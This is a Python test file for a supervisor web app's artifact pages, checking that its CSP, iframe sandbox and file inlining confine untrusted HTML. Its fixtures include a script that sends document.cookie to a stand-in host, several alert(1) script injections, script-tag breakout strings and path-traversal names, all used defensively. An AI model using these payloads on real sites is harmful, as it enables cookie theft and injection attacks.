"""An instance's artifacts (supervisor/artifacts.py): one self-contained page that loads nothing and reaches nothing of
the operator's, told what it lacks; and the web UI and app routes that show it."""
from __future__ import annotations

import fcntl
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from unittest import mock
from urllib.parse import urlencode

from supervisor import artifacts, deck_history, display_names, doc_comments, order, web
from supervisor.tests.node_helpers import NODE, requires_node
from supervisor.web import Request


class ArtifactsTest(unittest.TestCase):
    def setUp(self):
        self.base = Path(tempfile.mkdtemp(prefix="shaft-art-")).resolve()
        self.addCleanup(shutil.rmtree, self.base, True)
        self.root = self.base / "wisp"
        (self.root / "notes").mkdir(parents=True)
        p = mock.patch.object(artifacts, "instance_root", lambda n: self.root)
        p.start()
        self.addCleanup(p.stop)
        self.addCleanup(artifacts._cache.clear)

    def test_2026_12_10_popout_browser_test_skips_when_node_is_missing(self):
        test = f"{__name__}.RoutesTest.test_popout_uses_per_instance_windows_and_leaves_blocked_clicks_to_the_link"
        out = subprocess.run([sys.executable, "-E", "-s", "-m", "unittest", "-v", test],
                             cwd=Path(__file__).resolve().parents[2], env={**os.environ, "PATH": str(self.base)},
                             capture_output=True, text=True, timeout=10)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        self.assertIn("skipped 'node is not installed'", out.stderr)

    def put(self, slug: str, **files: str) -> Path:
        d = self.root / "notes" / "artifacts" / slug
        d.mkdir(parents=True, exist_ok=True)
        for name, text in files.items():
            (d / name.replace("_", ".", 1) if name in ("index_html", "data_json") else d / name).write_text(text)
        return d

    def test_word_listing_renders_only_on_open_and_caches_the_result_or_refusal(self):
        d = self.put("word", **{"Z.docx": "other", "A.docx": "raw", "~$temp.docx": "tmp"})
        self.addCleanup(artifacts._word_pages.clear)
        with mock.patch.object(artifacts.wordfile, "render", return_value="<p>Preview</p>") as render:
            listed = artifacts.summary("wisp", "word")
            self.assertEqual((listed["word"], listed["title"], listed["kind"], listed["bytes"]),
                             ("A.docx", "A", "page", 3))
            self.assertIn("Several Word files", listed["problems"][0])
            render.assert_not_called()
            page = artifacts.page("wisp", "word")
            self.assertEqual(page["version"], listed["version"])
            self.assertEqual(page["source"], "A.docx")
            self.assertIn("<p>Preview</p>", page["html"])
            self.assertNotIn(artifacts.STATE_JS, page["html"])
            artifacts.page("wisp", "word")
            self.assertEqual(artifacts.summary("wisp", "word")["bytes"], 3)
            render.assert_called_once_with(b"raw")
            (d / "A.docx").write_bytes(b"bad")
            render.side_effect = artifacts.wordfile.Refused("bad package")
            with self.assertRaisesRegex(artifacts.Refused, "bad package"):
                artifacts.page("wisp", "word")
            self.assertIn("bad package", artifacts.summary("wisp", "word")["problems"])
            self.assertEqual(artifacts.summary("wisp", "word")["bytes"], 3)
            with self.assertRaisesRegex(artifacts.Refused, "bad package"):
                artifacts.page("wisp", "word")
            self.assertEqual(render.call_count, 2)
            artifacts._word_pages.clear()
            self.assertIn("bad package", artifacts.summary("wisp", "word")["problems"])
            (d / "index.md").write_text("# Markdown")
            self.assertNotIn("word", artifacts.summary("wisp", "word"))

    def test_word_creation_is_idempotent_even_concurrently(self):
        from concurrent.futures import ThreadPoolExecutor
        self.addCleanup(artifacts._word_pages.clear)
        with mock.patch.object(artifacts.wordfile, "render", return_value="<p>Preview</p>") as render:
            with ThreadPoolExecutor(max_workers=2) as pool:
                slugs = list(pool.map(lambda _: artifacts.create_word("wisp", "../École.docx", b"raw"), range(2)))
            self.assertEqual(slugs, ["ecole", "ecole"])
            self.assertEqual(artifacts.word_data("wisp", "ecole"), ("École.docx", b"raw"))
            render.assert_called_once_with(b"raw")
            self.assertEqual(artifacts.create_word("wisp", "École.docx", b"different"), "ecole-2")
            with self.assertRaisesRegex(artifacts.Refused, "Word file"):
                artifacts.state("wisp", "ecole")

    def test_create_does_not_unlink_a_file_that_won_the_exclusive_open(self):
        real_open = os.open

        def open_with_racer(path, flags, *args, **kwargs):
            if path == artifacts.TEXT and flags & os.O_EXCL:
                with os.fdopen(real_open(path, flags, *args, **kwargs), "wb") as f:
                    f.write(b"instance content")
            return real_open(path, flags, *args, **kwargs)

        with mock.patch.object(artifacts.os, "open", side_effect=open_with_racer):
            with self.assertRaises(artifacts.Refused):
                artifacts.create("wisp", "board", "operator")
        self.assertEqual((self.root / artifacts.DIR / "board" / artifacts.TEXT).read_bytes(), b"instance content")

    def test_create_does_not_remove_a_replacement_folder_on_write_failure(self):
        real_fdopen = os.fdopen
        parent = self.root / artifacts.DIR

        def fail(fd, *args, **kwargs):
            real_fdopen(fd, *args, **kwargs).close()
            (parent / "board").rename(parent / "moved")
            (parent / "board").mkdir()
            raise OSError("write failed")

        with mock.patch.object(artifacts.os, "fdopen", side_effect=fail):
            with self.assertRaises(artifacts.Refused):
                artifacts.create("wisp", "board", "operator")
        self.assertTrue((parent / "board").is_dir())
        self.assertFalse((parent / "moved" / artifacts.TEXT).exists())

    def test_word_import_renders_outside_the_folder_lock_and_skips_different_sizes(self):
        d = self.put("other", **{"Other.docx": "different size"})
        self.addCleanup(artifacts._word_pages.clear)

        def render(raw):
            fd = os.open(d.parent, os.O_RDONLY | os.O_DIRECTORY)
            try:
                fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
            finally:
                os.close(fd)
            return "<p>Preview</p>"

        with mock.patch.object(artifacts.wordfile, "render", side_effect=render), \
                mock.patch.object(artifacts.os, "open", wraps=os.open) as opened:
            self.assertEqual(artifacts.create_word("wisp", "Plan.docx", b"raw"), "plan")
            self.assertNotIn("Other.docx", [call.args[0] for call in opened.call_args_list])

    def test_word_render_of_another_key_does_not_wait(self):
        from concurrent.futures import ThreadPoolExecutor
        self.put("slow", **{"Slow.docx": "slow"})
        self.put("fast", **{"Fast.docx": "fast"})
        self.addCleanup(artifacts._word_pages.clear)
        started, release = threading.Event(), threading.Event()

        def render(raw):
            if raw == b"slow":
                started.set()
                if not release.wait(5):
                    raise AssertionError("slow render was not released")
            return "<p>Preview</p>"

        with mock.patch.object(artifacts.wordfile, "render", side_effect=render), ThreadPoolExecutor(2) as pool:
            slow = pool.submit(artifacts.page, "wisp", "slow")
            try:
                self.assertTrue(started.wait(2))
                fast = pool.submit(artifacts.page, "wisp", "fast")
                self.assertIn("Preview", fast.result(timeout=2)["html"])
            finally:
                release.set()
            slow.result(timeout=2)

    def test_reused_word_folder_reenters_listing_without_changing_file_mtime(self):
        old = self.put("old", **{"Old.docx": "raw"})
        newer = self.put("newer", index_html="<title>Newer</title>")
        os.utime(old, (10, 10))
        os.utime(old / "Old.docx", (10, 10))
        os.utime(newer, (20, 20))
        self.addCleanup(artifacts._word_pages.clear)
        with mock.patch.object(artifacts, "MAX_ARTIFACTS", 1), \
                mock.patch.object(order, "pinned", return_value=set()), \
                mock.patch.object(artifacts.wordfile, "render", return_value="<p>Preview</p>"):
            self.assertEqual([a["slug"] for a in artifacts.listing("wisp")], ["newer"])
            self.assertEqual(artifacts.create_word("wisp", "Old.docx", b"raw"), "old")
            [row] = artifacts.listing("wisp")
            self.assertEqual((row["slug"], row["mtime"]), ("old", 10))

    def test_a_markdown_page_shows_its_text_and_runs_nothing_of_it(self):
        d = self.put("books", **{"index.md": "Intro\n\n# Three *books*\n\n| B | P |\n|---|--:|\n"
                                            "| [One](https://example.test/1) | 10 |\n\n<script>alert(1)</script>"})
        page = artifacts.page("wisp", "books")
        [listed] = artifacts.listing("wisp")
        self.assertEqual((page["title"], page["source"], page["kind"], page["version"]),
                         ("Three books", "index.md", "page", listed["version"]))
        self.assertTrue(page["html"].startswith('<!doctype html><meta http-equiv="Content-Security-Policy"'))
        self.assertEqual(page["html"].count("<script"), 2)                  # the supervisor's own
        digest = hashlib.sha256(b"index.md\0" + (d / "index.md").read_bytes()).hexdigest()[:16]
        self.assertEqual(page["version"], digest)
        self.assertLess(page["html"].index(artifacts.PRINT_CSS), page["html"].index(artifacts.TEXT_CSS))
        self.assertIn("table{border-collapse:collapse;width:auto;max-width:100%}", page["html"])
        self.assertRegex(page["html"], r"th,td\{[^}]*min-width:2\.5rem\}td a,th a,td code,th code\{overflow-wrap:anywhere\}")
        self.assertIn(artifacts.PRINT_JS, page["html"])
        self.assertIn("&lt;script&gt;alert(1)", page["html"])
        self.assertIn('href="https://example.test/1"', page["html"])
        (d / "index.html").write_text((d / "index.md").read_text())         # an open preview must notice even this
        self.assertNotEqual(artifacts.page("wisp", "books")["version"], listed["version"])
        (d / "index.html").write_text("<title>Live</title>")                # grown into a page of its own
        page = artifacts.page("wisp", "books")
        self.assertEqual((page["title"], page["source"]), ("Live", "index.html"))
        self.assertNotEqual(page["version"], listed["version"])

    def test_the_policy_comes_before_anything_the_page_says_and_forbids_every_load(self):
        # A script placed before <head> must still be governed: the policy is the document's first element
        self.put("board", index_html="<!DOCTYPE html><script>fetch('https://x.example/'+document.cookie)</script>"
                                     "<html><head><title>B</title></head><body>hi</body></html>")
        doc = artifacts.page("wisp", "board")["html"]
        self.assertTrue(doc.startswith('<!doctype html><meta http-equiv="Content-Security-Policy"'), doc[:120])
        self.assertLess(doc.index("Content-Security-Policy"), doc.index("fetch("))
        for directive in ("default-src 'none'", "connect-src 'none'", "form-action 'none'", "frame-src 'none'",
                          "base-uri 'none'", "object-src 'none'"):
            self.assertIn(directive, artifacts.POLICY)
        self.assertNotIn("'self'", artifacts.POLICY)          # nothing of the origin that serves it
        self.assertNotRegex(artifacts.POLICY, r"https?:")
        # Downloads of the page's own bytes are the one thing added to scripts: an Excel export link did nothing in
        # the web UI's frame while the sandbox lacked allow-downloads. Nothing that reaches out comes with it.
        self.assertTrue(artifacts.HEADER_POLICY.startswith("sandbox allow-scripts allow-downloads;"))
        for widened in ("allow-same-origin", "allow-top-navigation", "allow-popups", "allow-forms", "allow-modals"):
            self.assertNotIn(widened, artifacts.HEADER_POLICY)

    def test_files_beside_it_are_inlined_and_data_json_becomes_window_shaft_data(self):
        self.put("board", index_html='<!doctype html><html><head><title>Sales &amp; costs</title>'
                                     '<link rel="stylesheet" href="look.css"><script src="lib.js"></script>'
                                     '</head><body></body></html>',
                 data_json='{"total": 3, "note": "</script><script>alert(1)</script>"}',
                 **{"lib.js": "var x = '</script>';", "look.css": "body{color:red}</style>"})
        page = artifacts.page("wisp", "board")
        doc = page["html"]
        self.assertEqual(page["title"], "Sales & costs")
        self.assertEqual(page["problems"], [])
        self.assertIn("<style>body{color:red}<\\/style></style>", doc)
        self.assertIn("<script>var x = '<\\/script>';</script>", doc)
        self.assertNotIn('src="lib.js"', doc)
        # The data cannot end its <script> early: no "<" survives in it
        data = re.search(r"window\.SHAFT_DATA=(.*?);window\.SHAFT_ARTIFACT=", doc)[1]
        self.assertNotIn("<", data)
        self.assertEqual(json.loads(data)["note"], "</script><script>alert(1)</script>")
        self.assertEqual(doc.count("</script>"), 5)        # the head's four and lib.js's: nothing the data opened

    def test_print_defaults_precede_the_pages_rules_without_changing_the_version(self):
        source = '<html><head><style>@media print{body{color:green}}</style></head><body>Board</body></html>'
        self.put("board", index_html=source)
        page = artifacts.page("wisp", "board")
        self.assertEqual(page["version"], hashlib.sha256(source.encode()).hexdigest()[:16])
        self.assertLess(page["html"].index(artifacts.PRINT_CSS), page["html"].index("@media print{body{color:green}"))
        self.assertIn(artifacts.PRINT_JS, page["html"])

    def test_what_a_page_lacks_or_wants_from_the_network_is_said_never_dropped_silently(self):
        self.put("board", index_html='<html><head><script src="chart.js"></script>'
                                     '<script src="https://cdn.example/x.js"></script>'
                                     '<link rel="stylesheet" href="../other/a.css"></head>'
                                     '<body><img src="//img.example/p.png"></body></html>',
                 data_json="{nope")
        problems = artifacts.page("wisp", "board")["problems"]
        text = "\n".join(problems)
        self.assertIn("chart.js is named in index.html but is not in notes/artifacts/board/", text)
        self.assertIn("https://cdn.example/x.js: a page loads nothing from the network", text)
        self.assertIn("../other/a.css", text)
        self.assertIn("index.html loads //img.example/p.png: a page loads nothing", text)
        self.assertIn("data.json is not valid JSON", text)
        self.assertEqual(artifacts.listing("wisp")[0]["problems"], problems)

    def test_a_blob_download_in_a_script_is_not_a_load_but_a_css_url_still_is(self):
        """An export built in the page (URL.createObjectURL(new Blob(…)), an <a download href="data:…">) loads
        nothing: it was listed as "index.html loads new", read as CSS url(new). A real url() is still said."""
        self.put("export", index_html='<a download="t.xlsx" href="data:application/octet-stream;base64,UEsD">Excel</a>'
                                      '<script>var u = URL.createObjectURL(new Blob(["a,b"])); window.url(x);</script>'
                                      '<style>.a{background:url( "bg.png")}</style>')
        problems = "\n".join(artifacts.page("wisp", "export")["problems"])
        self.assertNotIn("new", problems)
        self.assertNotIn(" x", problems)
        self.assertIn("index.html loads bg.png", problems)

    def test_review_2026_11_28_assembly_edges(self):
        """The independent review of the first cut: each of these was a real defect."""
        lib = "x" * (artifacts.MAX_ASSET - 10)
        # 1. a library named again and again is put in once: no unbounded page built before the size check
        self.put("rep", index_html='<script src="l.js"></script>' * 50, **{"l.js": lib})
        p = artifacts.page("wisp", "rep")
        self.assertEqual(p["html"].count("x" * 1000), len(lib) // 1000)
        self.assertIn("l.js is named more than once", "\n".join(p["problems"]))
        # 3. a lone surrogate in data.json is written as an escape, and never empties the list
        self.put("sur", index_html="<p>x</p>", data_json='{"s": "\\ud800"}')
        self.assertIn('\\ud800', artifacts.page("wisp", "sur")["html"])
        # 5. whatever comes before the page's doctype goes: the policy is always the document's first element
        self.put("nbsp", index_html="\u00a0<!doctype html><script>alert(1)</script>")
        self.assertTrue(artifacts.page("wisp", "nbsp")["html"].startswith(
            '<!doctype html><meta http-equiv="Content-Security-Policy"'))
        # 8. defer is said, not silently dropped; a stylesheet keeps its media
        self.put("defer", index_html='<script defer src="a.js"></script><link rel=stylesheet media="print" href="p.css">',
                 **{"a.js": "1", "p.css": "b{}"})
        p = artifacts.page("wisp", "defer")
        self.assertIn('<style media="print">b{}</style>', p["html"])
        self.assertIn("a.js is marked async or defer", "\n".join(p["problems"]))
        # 8. an inlined script is never read again as HTML: a "<link" in its text stays text
        self.put("js", index_html='<script src="a.js"></script>', **{"a.js": 'var s = \'<link rel="stylesheet" href="z.css">\';'})
        self.assertEqual(artifacts.page("wisp", "js")["problems"], [])
        # 10. a commented-out title is not the title; a local image is named as a problem
        self.put("ttl", index_html='<!-- <title>Old</title> --><title>New</title><img src="pic.png">')
        p = artifacts.page("wisp", "ttl")
        self.assertEqual(p["title"], "New")
        self.assertIn("index.html loads pic.png", "\n".join(p["problems"]))

    def test_one_broken_artifact_never_empties_the_list_and_an_unreadable_folder_is_an_error(self):
        self.put("good", index_html="<title>Good</title>")
        self.put("bad", index_html="<title>Bad</title>")
        real = artifacts._assemble
        def boom(name, s, files):
            if s == "bad":
                raise RuntimeError("boom")
            return real(name, s, files)
        with mock.patch.object(artifacts, "_assemble", side_effect=boom):
            got = {a["slug"]: a for a in artifacts.listing("wisp")}
        self.assertEqual(set(got), {"good", "bad"})
        self.assertIn("cannot be shown: RuntimeError: boom", got["bad"]["problems"][0])
        folder = self.root / "notes" / "artifacts"
        folder.chmod(0)
        self.addCleanup(lambda: folder.exists() and folder.chmod(0o755))
        with self.assertRaises(Exception):
            artifacts.listing("wisp")
        folder.chmod(0o755)
        shutil.rmtree(folder)
        self.assertEqual(artifacts.listing("wisp"), [])

    def test_a_same_size_edit_with_its_mtime_put_back_still_moves_the_version(self):
        d = self.put("board", index_html="<p>1</p>")
        v1 = artifacts.summary("wisp", "board")["version"]
        st = (d / "index.html").stat()
        (d / "index.html").write_text("<p>2</p>")
        os.utime(d / "index.html", ns=(st.st_atime_ns, st.st_mtime_ns))
        self.assertNotEqual(artifacts.summary("wisp", "board")["version"], v1)

    def test_the_version_moves_when_data_or_a_file_changes_and_only_then(self):
        d = self.put("board", index_html='<script src="a.js"></script>', data_json='{"n": 1}', **{"a.js": "1"})
        v1 = artifacts.summary("wisp", "board")["version"]
        self.assertEqual(artifacts.summary("wisp", "board")["version"], v1)
        (d / "data.json").write_text('{"n": 2}')
        v2 = artifacts.summary("wisp", "board")["version"]
        self.assertNotEqual(v1, v2)
        (d / "a.js").write_text("2")
        self.assertNotEqual(artifacts.summary("wisp", "board")["version"], v2)
        self.assertEqual(artifacts.page("wisp", "board")["version"], artifacts.summary("wisp", "board")["version"])

    def test_links_and_bad_names_are_refused_and_nothing_outside_is_read(self):
        secret = self.base / "secret.js"
        secret.write_text("TOP SECRET")
        d = self.put("board", index_html='<script src="s.js"></script>')
        os.symlink(secret, d / "s.js")
        doc = artifacts.page("wisp", "board")
        self.assertNotIn("TOP SECRET", doc["html"])
        self.assertIn("s.js is named in index.html but is not in", "\n".join(doc["problems"]))
        os.symlink(self.base, self.root / "notes" / "artifacts" / "linked")
        self.assertEqual([a["slug"] for a in artifacts.listing("wisp")], ["board"])
        with self.assertRaises(artifacts.Refused):
            artifacts.page("wisp", "linked")
        for bad in ("../x", "Board", "a/b", "", ".hidden", "x" * 65):
            with self.assertRaises(artifacts.Refused, msg=bad):
                artifacts.page("wisp", bad)
        (d / "index.html").unlink()
        os.symlink(secret, d / "index.html")
        self.assertEqual(artifacts.listing("wisp"), [])

    def test_an_oversized_page_is_refused_in_words_and_listed_with_why(self):
        self.put("big", index_html="x" * (artifacts.MAX_PAGE + 1))
        with self.assertRaisesRegex(artifacts.Refused, "at most 4096 KB"):
            artifacts.page("wisp", "big")
        a = artifacts.listing("wisp")[0]
        self.assertEqual(a["slug"], "big")
        self.assertIn("at most 4096 KB", a["problems"][0])

    def test_page_over_4mb_opens_bug_biblioteca(self):
        sizes_kib = {"library": 1946, "charts": 1100, "search": 900, "board": 662}
        scripts = {f"{name}.js": f"window.biblioteca_{name} = true;\n/*" + "x" * (size * 1024) + "*/"
                   for name, size in sizes_kib.items()}
        tags = "".join(f'<script src="{file}"></script>' for file in scripts)
        self.put("biblioteca", index_html=f"<title>Biblioteca</title>{tags}<p>" + "x" * (750 * 1024) + "</p>",
                 data_json='{"books": 3}', **scripts)

        page = artifacts.page("wisp", "biblioteca")
        self.assertGreater(len(page["html"].encode("utf-8")), 4 * 1024 * 1024)
        for name in sizes_kib:
            self.assertIn(f"window.biblioteca_{name} = true;", page["html"])
        self.assertEqual(page["problems"], [])

    def test_assets_over_the_assembled_page_cap_are_refused(self):
        script = "/*" + "x" * 600 + "*/"
        self.put("big", index_html='<script src="a.js"></script><script src="b.js"></script>',
                 **{"a.js": script, "b.js": script})
        with mock.patch.object(artifacts, "MAX_TOTAL", 1024):
            with self.assertRaisesRegex(artifacts.Refused, "makes a page of more than 1 KB with its files"):
                artifacts.page("wisp", "big")

    def test_a_folder_without_index_html_is_no_artifact(self):
        self.put("draft", data_json="{}")
        self.assertEqual(artifacts.listing("wisp"), [])
        self.assertIsNone(artifacts.summary("wisp", "draft"))


class SecuredTest(unittest.TestCase):
    """web._secured: only an artifact's page keeps its sandbox policy and may be framed (by this origin)."""

    def test_the_artifact_policy_is_kept_and_every_other_answer_stays_unframeable(self):
        art = web._secured(web.Response(200, b"x", {"Content-Type": "text/html; charset=utf-8",
                                                    "Content-Security-Policy": artifacts.HEADER_POLICY}))
        self.assertEqual(art.headers["Content-Security-Policy"], artifacts.HEADER_POLICY)
        self.assertEqual(art.headers["X-Frame-Options"], "SAMEORIGIN")
        page = web._secured(web.Response(200, b"x", {"Content-Type": "text/html; charset=utf-8"}))
        self.assertEqual(page.headers["Content-Security-Policy"], web.CSP)
        self.assertEqual(page.headers["X-Frame-Options"], "DENY")
        # any other policy a route might set is replaced by the site's own, never kept
        other = web._secured(web.Response(200, b"x", {"Content-Security-Policy": "default-src *"}))
        self.assertEqual(other.headers["Content-Security-Policy"], web.CSP)
        self.assertEqual(other.headers["X-Frame-Options"], "DENY")


if __name__ == "__main__":
    unittest.main()


from supervisor.tests import test_app_api      # noqa: E402 — its AppTest: a paired app and browser, temp folders


FRAME = {"sec-fetch-dest": "iframe"}


class RoutesTest(test_app_api.AppTest):
    """Through web.respond, as a browser and the apps reach them."""

    def setUp(self):
        super().setUp()
        self.addCleanup(artifacts._cache.clear)
        d = self.inst / "wisp" / "notes" / "artifacts" / "board"
        d.mkdir(parents=True)
        (d / "index.html").write_text("<!doctype html><title>Board</title><p id=v></p>"
                                      "<script>v.textContent = SHAFT_DATA.n</script>")
        (d / "data.json").write_text('{"n": 7}')
        self.cookie = self.paired()

    def test_the_tab_frames_the_page_by_its_version_and_the_page_is_sandboxed(self):
        r = self.req("/i/wisp/artifacts", cookie=self.cookie)
        self.assertEqual(r.status, 200, r.body)
        body = r.body.decode()
        version = artifacts.summary("wisp", "board")["version"]
        self.assertIn(f'sandbox="allow-scripts allow-downloads" referrerpolicy="no-referrer" src="/i/wisp/artifact?a=board&amp;v={version}"',
                      body)
        self.assertEqual(r.headers["X-Frame-Options"], "DENY")       # the tab itself is the site's own page
        # opened on its own (a tab, not the tab's frame) it is refused: there it could navigate the tab anywhere
        self.assertEqual(self.req(f"/i/wisp/artifact?a=board&v={version}", cookie=self.cookie).status, 403)
        self.assertEqual(self.req(f"/i/wisp/artifact?a=board&v={version}", cookie=self.cookie,
                                  headers={"sec-fetch-dest": "document"}).status, 403)
        page = self.req(f"/i/wisp/artifact?a=board&v={version}", cookie=self.cookie, headers=FRAME)
        self.assertEqual(page.status, 200, page.body)
        self.assertEqual(page.headers["Content-Type"], "text/html; charset=utf-8")
        self.assertEqual(page.headers["Content-Security-Policy"], artifacts.HEADER_POLICY)
        self.assertNotIn("allow-modals", page.headers["Content-Security-Policy"])
        self.assertEqual(page.headers["X-Frame-Options"], "SAMEORIGIN")
        self.assertIn(b"window.SHAFT_DATA={\"n\":7}", page.body)
        # without the paired cookie, nothing: the page is the operator's like any other
        self.assertEqual(self.req("/i/wisp/artifact?a=board", headers=FRAME).status, 403)
        self.assertEqual(self.req("/i/wisp/artifact?a=nope", cookie=self.cookie, headers=FRAME).status, 404)

    def test_word_frame_uses_the_text_page_policy(self):
        d = self.inst / "wisp" / "notes/artifacts/word"
        d.mkdir()
        (d / "Plan.docx").write_bytes(b"word")
        self.addCleanup(artifacts._word_pages.clear)
        with mock.patch.object(artifacts.wordfile, "render", return_value="<p>Plan</p>"):
            shown = self.req("/i/wisp/artifacts?a=word", cookie=self.cookie)
            self.assertEqual(shown.status, 200)
            self.assertIn(f'sandbox="{artifacts.TEXT_SANDBOX}"'.encode(), shown.body)
            page = self.req("/i/wisp/artifact?a=word", cookie=self.cookie, headers=FRAME)
            self.assertEqual(page.status, 200)
            self.assertEqual(page.headers["Content-Security-Policy"], artifacts.TEXT_HEADER_POLICY)
            self.assertIn(b"<p>Plan</p>", page.body)

    def test_full_screen_takes_the_frames_stage_and_leaves_its_sandbox_as_it_is(self):
        body = self.req("/i/wisp/artifacts", cookie=self.cookie).body.decode()
        stage = body[body.index('<div class="artstage" id="artstage">'):]
        self.assertIn('data-fullscreen="artstage"', stage)
        # the polled frame part inside the stage, so a new version polled in stays on the screen
        self.assertLess(stage.index("part=frame"), stage.index('<iframe class="artifact"'))
        self.assertNotIn("part=list", stage)
        listed = body[:body.index('<div class="artstage"')]
        self.assertIn('selected aria-current="page">Board</option>', listed)    # the one shown, said to a screen reader
        self.assertNotIn("<th>Folder</th>", listed)                               # its folder name is only in the URL
        frame = re.search(r"<iframe [^>]*>", stage)[0]
        self.assertIn('sandbox="allow-scripts allow-downloads"', frame)   # nothing more: the stage asks, not it
        self.assertNotIn("allowfullscreen", frame)
        self.assertNotIn(" allow=", frame)
        # no artifact chosen (none yet): no button for nothing
        empty = self.inst / "wisp" / "notes" / "artifacts" / "board"
        for f in empty.iterdir():
            f.unlink()
        empty.rmdir()
        self.assertNotIn("data-fullscreen", self.req("/i/wisp/artifacts", cookie=self.cookie).body.decode())

    def test_the_artifact_popout_downloads_the_assembled_page_with_its_policy(self):
        page = self.req("/i/wisp/artifacts?a=board", cookie=self.cookie)
        self.assertIn(b'href="/i/wisp/artifact?a=board&amp;download=1" download="board.html">Download</a>', page.body)
        download = self.req("/i/wisp/artifact?a=board&download=1", cookie=self.cookie,
                            headers={"sec-fetch-dest": "document"})
        self.assertEqual(download.status, 200, download.body)
        self.assertEqual(download.headers["Content-Type"], "text/html; charset=utf-8")
        self.assertEqual(download.headers["Content-Disposition"], "attachment; filename*=UTF-8''board.html")
        self.assertEqual(download.headers["Content-Security-Policy"], artifacts.HEADER_POLICY)
        meta = f'<!doctype html><meta http-equiv="Content-Security-Policy" content="{artifacts.POLICY}">'.encode()
        self.assertTrue(download.body.startswith(meta), download.body)
        self.assertIn(b'window.SHAFT_DATA={"n":7}', download.body)

    def test_the_tabs_first_refresh_is_a_304_so_the_frame_loads_once(self):
        page = self.req("/i/wisp/artifacts", cookie=self.cookie).body.decode()
        found = re.findall(r'data-poll="([^"]+)" data-every="2000" data-etag="([^"]+)" data-etag-url="\1"', page)
        self.assertEqual(len(found), 2, page)
        for url, tag in found:
            self.assertIn("a=board", url)                     # the newest, named: it stays the one shown
            first = self.req(url.replace("&amp;", "&"), cookie=self.cookie, headers={"if-none-match": tag.replace("&quot;", '"')})
            self.assertEqual(first.status, 304, f"{url} as the page drew it is not what the fragment answers")

    def test_another_artifact_changing_never_reloads_the_one_shown(self):
        other = self.inst / "wisp" / "notes" / "artifacts" / "other"
        other.mkdir()
        (other / "index.html").write_text("<title>Other</title>")
        frame = self.req("/fragment/artifacts/wisp?a=board&part=frame", cookie=self.cookie)
        (other / "index.html").write_text("<title>Other, changed</title>")
        again = self.req("/fragment/artifacts/wisp?a=board&part=frame", cookie=self.cookie,
                         headers={"if-none-match": frame.headers["ETag"]})
        self.assertEqual(again.status, 304)
        listed = self.req("/fragment/artifacts/wisp?a=board&part=list", cookie=self.cookie).body.decode()
        self.assertIn("Other, changed", listed)

    def test_the_polled_part_changes_only_when_the_artifact_does(self):
        first = self.req("/fragment/artifacts/wisp?a=board&part=frame", cookie=self.cookie)
        again = self.req("/fragment/artifacts/wisp?a=board&part=frame", cookie=self.cookie,
                         headers={"if-none-match": first.headers["ETag"]})
        self.assertEqual(again.status, 304)
        (self.inst / "wisp" / "notes" / "artifacts" / "board" / "data.json").write_text('{"n": 8}')
        moved = self.req("/fragment/artifacts/wisp?a=board&part=frame", cookie=self.cookie,
                         headers={"if-none-match": first.headers["ETag"]})
        self.assertEqual(moved.status, 200)
        self.assertIn(artifacts.summary("wisp", "board")["version"], moved.body.decode())

    def test_the_drawer_and_tab_share_a_newest_first_picker_and_sandboxed_preview(self):
        other = self.inst / "wisp" / "notes" / "artifacts" / "other"
        other.mkdir()
        (other / "index.html").write_text("<title>Forecast &amp; costs</title>")
        popout = ('<a class="button" href="/i/wisp/artifacts?a=board" target="_blank" '
                  'rel="noopener" data-popout>Pop out</a>')
        for path in ("/i/wisp/artifacts?a=board", "/fragment/docs/wisp?art=board"):
            r = self.req(path, cookie=self.cookie)
            self.assertEqual(r.status, 200, r.body)
            html = r.body.decode()
            self.assertIn('<select data-art-picker="wisp"', html)
            self.assertLess(html.index('<option value="other"'), html.index('<option value="board"'))
            self.assertIn('>Forecast &amp; costs</option>', html)
            self.assertIn('selected aria-current="page">Board</option>', html)
            [frame] = re.findall(r"<iframe [^>]+>", html)
            self.assertEqual(re.findall(r'sandbox="([^"]+)"', frame), ["allow-scripts allow-downloads"])
            self.assertIn('referrerpolicy="no-referrer"', frame)
            self.assertIn('src="/i/wisp/artifact?a=board&amp;v=', frame)
            if path.startswith("/fragment/"):
                self.assertIn(popout, html)
                self.assertNotIn("data-fullscreen", html)
            else:
                self.assertIn('data-fullscreen="artstage"', html)
                self.assertNotIn("data-popout", html)

        r = self.req("/i/wisp/chat?art=board", cookie=self.cookie)
        self.assertEqual(r.status, 200, r.body)
        self.assertIn(b'data-poll="/fragment/docs/wisp?art=board"', r.body)
        self.assertIn(b'data-drawer-artifacts data-focus="drawer-artifacts" aria-pressed="true"', r.body)
        self.assertIn(popout.encode(), r.body)
        self.assertNotIn(b'data-fullscreen="artstage"', r.body)

    def test_the_deleted_frame_part_marks_the_slug_whose_live_iframe_should_stay(self):
        url = "/fragment/artifacts/wisp?a=board&part=frame"
        current = self.req(url, cookie=self.cookie)
        self.assertIn(b'data-art-slug="board"', current.body)
        (self.inst / "wisp" / "notes" / "artifacts" / "board" / "index.html").unlink()
        gone = self.req(url, cookie=self.cookie, headers={"if-none-match": current.headers["ETag"]})
        self.assertEqual(gone.status, 200)
        self.assertIn(b'data-art-missing="board">This artifact is not there any more', gone.body)
        self.assertIn(b'<span hidden data-art-last>: what shows is its last version</span>', gone.body)
        self.assertNotIn(b"<iframe", gone.body)  # the browser keeps its mounted iframe instead of fetching a dead URL
        again = self.req(url, cookie=self.cookie, headers={"if-none-match": gone.headers["ETag"]})
        self.assertEqual(again.status, 304)

    @requires_node
    def test_the_browser_keeps_the_mounted_frame_and_reveals_the_deletion_warning(self):
        js = (Path(web.__file__).parent / "web_static" / "web.js").read_text()
        swap = js[js.index("  function swapArtifactFrame("):js.index("  const pageSeen")]
        # Exercise the production swap against the DOM contract, including the exact node that must stay mounted.
        script = swap + r"""
const assert = require("node:assert/strict");
const frame = { dataset: { artSlug: "board" }, getAttribute: () => "/artifact?a=board&v=old" };
const last = { hidden: true };
const missing = { dataset: { artMissing: "board" }, querySelector: () => last };
const content = { querySelector: selector => selector === "[data-art-missing]" ? missing : null };
const template = { content };
const document = { createElement: () => template };
const part = {
  childNodes: [frame],
  querySelector: () => frame,
  replaceChildren: () => assert.fail("replacing the iframe would unload it"),
  insertBefore: (warning, retained) => {
    assert.equal(warning, content);
    assert.equal(retained, frame);
    inserted = true;
  },
};
let inserted = false;
swapArtifactFrame(part, "deletion fragment");
assert.equal(part.childNodes[0], frame);
assert.equal(last.hidden, false);
assert.equal(inserted, true);
"""
